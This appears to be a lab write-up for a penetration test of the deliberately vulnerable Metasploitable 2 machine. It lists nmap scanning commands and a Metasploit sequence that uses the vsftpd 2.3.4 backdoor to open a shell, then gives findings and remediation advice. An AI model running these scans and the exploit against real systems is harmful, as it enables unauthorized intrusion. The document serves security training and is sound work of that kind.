Overview
Task 5 is a full‑scope Vulnerability Assessment and Penetration Test (VAPT) performed on the Metasploitable 2 machine. This includes reconnaissance, scanning, enumeration, exploitation, CVSS scoring, and preparation of a professional VAPT report.

Tools Used
Kali Linux

Metasploitable 2

Nmap

Metasploit Framework

CVSS v3.1 Calculator

Objectives
Identify the target machine on the Host‑Only network.

Perform full Nmap scanning and enumeration.

Identify vulnerable services.

Exploit vulnerabilities using Metasploit.

Score vulnerabilities using CVSS v3.1.

Document findings with screenshots.

Methodology
1. Target Identification
Scan Host‑Only network:
nmap -sn 192.169.56.0/24

Identify Metasploitable via MAC address: 08:00:27:xx:xx:xx.

2. Nmap Full Scan
nmap -sV -A <target-ip>

Identify open ports and service versions.

3. Service Enumeration
nmap -sV <target-ip>

Identify vulnerable services (vsftpd, Samba, distcc, etc.).

4. OS Detection
nmap -O <target-ip>

Confirm Linux OS version.

5. Vulnerability Script Scan
nmap --script vuln <target-ip>

Identify CVEs and high‑risk services.

6. Exploitation (Example: vsftpd 2.3.4 Backdoor)
msfconsole

search vsftpd

use exploit/unix/ftp/vsftpd_234_backdoor

set RHOSTS <target-ip>

run

Capture shell access.

7. CVSS Scoring
Use CVSS v3.1 calculator.

Score vulnerabilities such as vsftpd backdoor (CVSS 10.0).

Screenshots Included
Nmap full scan

Service enumeration

OS detection

Vulnerability script scan

Metasploit module loaded

Exploit configuration

Successful shell access

CVSS score

Findings
Critical vsftpd 2.3.4 backdoor vulnerability.

High‑risk SMB null session vulnerability.

Multiple exploitable services present.

Remote code execution confirmed.

Remediation Recommendations
Remove outdated services (vsftpd 2.3.4).

Disable SMBv1 and enforce authentication.

Restrict unnecessary open ports.

Apply OS and service patches.

Implement network segmentation.

